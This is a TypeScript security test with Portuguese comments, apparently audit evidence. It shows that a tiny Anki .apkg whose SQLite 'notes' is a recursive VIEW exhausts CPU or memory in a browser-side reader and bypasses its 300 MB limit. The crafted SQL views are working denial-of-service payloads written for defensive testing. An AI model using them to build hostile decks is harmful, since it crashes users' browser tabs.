/**
 * SEC-F2-6 — `.apkg` de poucos KB com `notes` como VIEW: o leitor do navegador gasta CPU e memória sem teto.
 *
 * O teto de 300 MB de `lerApkg` (src/lib/anki/lerApkg.ts:29, `zipComTeto.ts`) conta os bytes DESCOMPACTADOS do zip e
 * do zstd. Mas o SQLite do arquivo é de quem o fez: `notes`, `cards`, `col` podem ser VIEWs, e o `sql.js` calcula o
 * conteúdo delas na consulta — fora de qualquer teto. Duas medidas, com o MESMO leitor do navegador rodando em Node
 * (`tests/harness/lerApkgNode.ts`):
 *   - CPU: `count(*)` sobre uma view recursiva → segundos (ou para sempre, sem `LIMIT`) numa leitura que não tem
 *     prazo nem botão de cancelar no worker (`leitorDeApkg.worker.ts`, `lerBaralho.ts`);
 *   - memória: 200 notas com `flds` de 2 MB geradas por `printf` → ~400 MB de string numa leitura de um arquivo de KB,
 *     acima do teto de 300 MB que o código promete.
 * Impacto: a aba (worker) de quem importa um baralho compartilhado hostil trava ou morre. Lado do cliente, sem
 * efeito no servidor.
 *
 * Rodar (da raiz):  npx vitest run -c security/evidence/F2/vitest.config.ts SEC-F2-6
 */
import { zipSync } from 'fflate'
import { describe, expect, it } from 'vitest'

import { abrirSqlite, lerApkg } from '../../../../tests/harness/lerApkgNode'

const MODELO = JSON.stringify({ '1': { name: 'Basic', flds: [{ name: 'Front', ord: 0 }, { name: 'Back', ord: 1 }] } })

async function apkgComView(viewDeNotas: string): Promise<Uint8Array> {
  const SQL = await abrirSqlite()
  const db = new SQL.Database()
  db.run(`CREATE TABLE col (id integer primary key, models text, decks text)`)
  db.run(`INSERT INTO col VALUES (1, ?, '{"1":{"name":"Hostil"}}')`, [MODELO])
  db.run(`CREATE TABLE cards (id integer primary key, nid integer, did integer, ord integer)`)
  db.run(viewDeNotas)
  const bytes = db.export()
  db.close()
  return zipSync({ 'collection.anki2': bytes, media: new TextEncoder().encode('{}') }, { level: 9 })
}

describe('SEC-F2-6 — SQLite do .apkg com VIEW fura o teto', () => {
  it('CPU: view recursiva de 30 milhões de linhas num arquivo de KB', async () => {
    const apkg = await apkgComView(
      `CREATE VIEW notes AS WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM r LIMIT 30000000)
       SELECT x AS id, 'g' || x AS guid, 1 AS mid, 'casa' || char(31) || 'house' AS flds, '' AS tags FROM r`,
    )
    const t0 = performance.now()
    const leitura = await lerApkg(apkg)
    const ms = performance.now() - t0
    console.log(
      `[SEC-F2-6 cpu] arquivo de ${apkg.length} bytes → ${ms.toFixed(0)} ms de leitura; totalNoArquivo=${leitura.totalNoArquivo}, ` +
        `notas=${leitura.notas.length}, truncado=${leitura.truncado} (sem LIMIT na view, não termina)`,
    )
    expect(apkg.length).toBeLessThan(10_000)
    expect(ms).toBeGreaterThan(2_000)
  })

  it('memória: 200 notas de 2 MB geradas pela view passam do teto de 300 MB', async () => {
    const apkg = await apkgComView(
      `CREATE VIEW notes AS WITH RECURSIVE r(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM r LIMIT 200)
       SELECT x AS id, 'g' || x AS guid, 1 AS mid,
              'w' || x || printf('%.*c', 2000000, 'a') || char(31) || 'v' || x AS flds, '' AS tags FROM r`,
    )
    const antes = process.memoryUsage()
    const leitura = await lerApkg(apkg)
    const depois = process.memoryUsage()
    const chars = leitura.notas.reduce((s, n) => s + n.frente.length + (n.camposBrutos ? JSON.stringify(n.camposBrutos).length : 0), 0)
    console.log(
      `[SEC-F2-6 memória] arquivo de ${apkg.length} bytes → ${leitura.notas.length} notas, ${(chars / 1e6).toFixed(0)} M caracteres ` +
        `retidos no resultado; heap ${((depois.heapUsed - antes.heapUsed) / 1e6).toFixed(0)} MB, rss ${((depois.rss - antes.rss) / 1e6).toFixed(0)} MB a mais`,
    )
    expect(apkg.length).toBeLessThan(10_000)
    expect(chars).toBeGreaterThan(300 * 1024 * 1024)
  })
})
